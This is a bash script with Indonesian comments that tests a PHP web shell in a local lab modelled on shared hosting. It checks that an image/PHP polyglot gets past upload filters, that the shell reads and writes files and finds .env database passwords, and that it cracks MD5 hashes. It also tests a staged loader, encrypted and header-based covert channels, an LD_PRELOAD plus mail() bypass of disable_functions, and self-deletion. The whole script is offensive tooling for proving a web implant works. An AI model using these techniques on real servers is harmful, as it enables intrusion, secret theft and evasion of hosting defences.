#!/usr/bin/env bash
# Lab reproduksi: implant vs profil PHP ala shared hosting (Hostinger/cPanel).
#
#   ./run_lab.sh
#
# Yang diuji:
#   1. upload ketat (3 tingkat) -> varian mana yang lolos
#   2. eksekusi implant di bawah disable_functions + open_basedir
#   3. jalur file (read/write/find) saat exec dimatikan
#   4. bypass LD_PRELOAD via mail() pada profil normal
#   5. bypass yang sama pada profil paranoid (mail/putenv dimatikan)
#
# Hasil dicetak PASS/FAIL per langkah dan diringkas di akhir.
set -u
# pengaman: lab tidak boleh pernah melahirkan proses tak terbatas
ulimit -u 300 2>/dev/null || true
cd "$(dirname "$0")/.." || exit 1
ROOT=/tmp/implant-lab
WEB=$ROOT/webroot
PORT=${PORT:-8082}
FAIL=0

say()  { printf '\n== %s\n' "$*"; }
pass() { printf 'PASS %s\n' "$*"; }
fail() { printf 'FAIL %s\n' "$*"; FAIL=$((FAIL+1)); }

SRV_PID=""
cleanup() {
  if [ -n "$SRV_PID" ] && kill -0 "$SRV_PID" 2>/dev/null; then
    kill "$SRV_PID" 2>/dev/null
    wait "$SRV_PID" 2>/dev/null
  fi
}
trap cleanup EXIT

start_server() { # start_server <ini>
  cleanup; sleep 0.5
  php -c "$1" -S "127.0.0.1:$PORT" -t "$WEB" "$WEB/router.php" >"$ROOT/server.log" 2>&1 &
  SRV_PID=$!
  sleep 1.5
  curl -s -o /dev/null --max-time 5 "http://127.0.0.1:$PORT/upload.php" && echo "server up ($1)"
}

python3 build.py >/dev/null || exit 1
KEY=$(cat decept.key)

rm -rf "$ROOT"; mkdir -p "$WEB/uploads" "$ROOT/tmp"
cp decept.php decept.jpg decept.phtml "$WEB"/
cp lab/router.php lab/upload.php "$WEB"/
printf '#!/bin/sh\ncat > /dev/null\n' > "$ROOT/sendmail_stub.sh"; chmod +x "$ROOT/sendmail_stub.sh"

gcc -shared -fPIC -o bypass.so bypass/ld.c || { echo "gcc gagal"; exit 1; }
CLIENT="python3 client.py -k decept.key"

start_server lab/hostinger.ini
URL="http://127.0.0.1:$PORT/decept.php"

say "1. upload ketat"
for tier in 1 2 3; do
  for f in decept.jpg decept.php; do
    R=$(curl -s -F "f=@$f;type=image/jpeg" "http://127.0.0.1:$PORT/upload.php?tier=$tier")
    echo "tier$tier $f -> $R"
  done
done
UP=$(curl -s -F "f=@decept.jpg;type=image/jpeg" "http://127.0.0.1:$PORT/upload.php?tier=2" | python3 -c 'import json,sys;print(json.load(sys.stdin).get("stored",""))')
if [ -n "$UP" ] && [ -f "$UP" ]; then
  pass "polyglot tersimpan di webroot: $UP"
  OUT=$($CLIENT -u "http://127.0.0.1:$PORT${UP#$WEB}" --gif probe 2>&1)
  echo "$OUT" | grep -q '"php"' && pass "polyglot dieksekusi lewat handler .jpg" || fail "polyglot tidak jalan: $OUT"
else
  fail "polyglot tidak tersimpan"
fi

say "2. probe di bawah disable_functions"
PROBE=$($CLIENT -u "$URL" probe)
echo "$PROBE" | head -c 600; echo
echo "$PROBE" | grep -q 'shell_exec' && pass "probe melaporkan vektor" || fail "probe kosong"
echo "$PROBE" | grep -q 'proc_open' && echo "$PROBE" | python3 -c 'import json,sys;d=json.load(sys.stdin);sys.exit(0 if d["vectors"]["proc_open"] is False else 1)' && pass "proc_open terdeteksi mati" || fail "proc_open tidak terdeteksi mati"

say "2b. kanal alternatif: header dan gzip"
$CLIENT -u "$URL" --header probe | grep -q '"php"' && pass "kanal header X-P/X-Q" || fail "kanal header"
$CLIENT -u "$URL" --gzip probe | grep -q '"php"' && pass "respons gzip" || fail "respons gzip"

say "3. exec vs jalur file"
OUT=$($CLIENT -u "$URL" exec "id"); echo "exec id -> $OUT"
[ "$OUT" = "[no-exec]" ] && pass "exec diblokir (sesuai profil)" || fail "exec tidak diblokir: $OUT"
$CLIENT -u "$URL" write "$ROOT/tmp/note.txt" --data decept.key >/dev/null
OUT=$($CLIENT -u "$URL" read "$ROOT/tmp/note.txt"); [ "$OUT" = "$KEY" ] && pass "write+read tetap jalan" || fail "file ops rusak: $OUT"
OUT=$($CLIENT -u "$URL" ls "$ROOT/tmp"); echo "$OUT" | grep -q note.txt && pass "list direktori jalan" || fail "ls rusak"
printf 'DB_PASSWORD=rahasia\nAPP_KEY=base64:abc\n' > "$ROOT/tmp/.env"
OUT=$($CLIENT -u "$URL" find "$ROOT/tmp"); echo "$OUT" | grep -q 'DB_PASSWORD' && pass "find membaca .env" || fail "find tidak menemukan .env: $OUT"

say "3b. vektor tambahan: ffi, hash, read range"
OUT=$($CLIENT -u "$URL" ffi "id"); [ -n "$OUT" ] && echo "ffi -> $OUT"
printf 'admin\nletmein\ns3cret\n' > "$ROOT/tmp/wl.txt"
H=$(printf 'letmein' | md5sum | cut -d' ' -f1)
OUT=$($CLIENT -u "$URL" hash "$H" --data "$ROOT/tmp/wl.txt")
[ "$OUT" = "[found] letmein" ] && pass "hash crack md5" || fail "hash: $OUT"
printf 'abcdefghij' > "$ROOT/tmp/r.txt"
OUT=$($CLIENT -u "$URL" read "$ROOT/tmp/r.txt" --range 2:4)
[ "$OUT" = "cdef" ] && pass "read offset:length" || fail "range: $OUT"

say "3c. loader bertahap, respons terenkripsi, append"
cp loader.php "$WEB/loader.php"
LURL="http://127.0.0.1:$PORT/loader.php"
$CLIENT -u "$LURL" write "$ROOT/tmp/stage2.php" --data decept.php >/dev/null
OUT=$($CLIENT -u "$LURL" stage "$ROOT/tmp/stage2.php")
echo "$OUT" | grep -q '"php"' && pass "loader menulis+menginclude stage2" || fail "loader: $OUT"
OUT=$($CLIENT -u "$URL" --enc probe)
echo "$OUT" | grep -q '"php"' && pass "respons terenkripsi" || fail "enc: $OUT"
$CLIENT -u "$URL" write "$ROOT/tmp/ap.txt" --data decept.key >/dev/null
$CLIENT -u "$URL" append "$ROOT/tmp/ap.txt" --data decept.key >/dev/null
[ "$(wc -c < "$ROOT/tmp/ap.txt")" = "$(( $(wc -c < decept.key) * 2 ))" ] && pass "append" || fail "append"

say "4. bypass LD_PRELOAD + mail() (profil Hostinger)"
$CLIENT -u "$URL" bypass "id > $ROOT/tmp/bypass-proof.txt" --data bypass.so >/dev/null
sleep 1
if [ -s "$ROOT/tmp/bypass-proof.txt" ]; then pass "perintah dieksekusi: $(cat "$ROOT/tmp/bypass-proof.txt")"
else fail "LD_PRELOAD tidak mengeksekusi"; fi

say "5. profil paranoid (mail/putenv dimatikan)"
start_server lab/paranoid.ini
OUT=$($CLIENT -u "$URL" bypass "id > $ROOT/tmp/bypass2.txt" --data bypass.so)
rm -f "$ROOT/tmp/bypass2.txt"; sleep 0.5
[ "$OUT" = "[no-bypass]" ] && pass "bypass berhenti bersih: $OUT" || fail "bypass masih jalan: $OUT"

say "6. self-destruct"
cp decept.php "$WEB/dead.php"
$CLIENT -u "http://127.0.0.1:$PORT/dead.php" destroy >/dev/null
sleep 0.5
[ ! -f "$WEB/dead.php" ] && pass "shell menghapus dirinya sendiri" || fail "self-destruct gagal"

echo
if [ "$FAIL" -eq 0 ]; then echo "SEMUA LANGKAH LULUS"; else echo "$FAIL langkah gagal"; fi
exit "$FAIL"
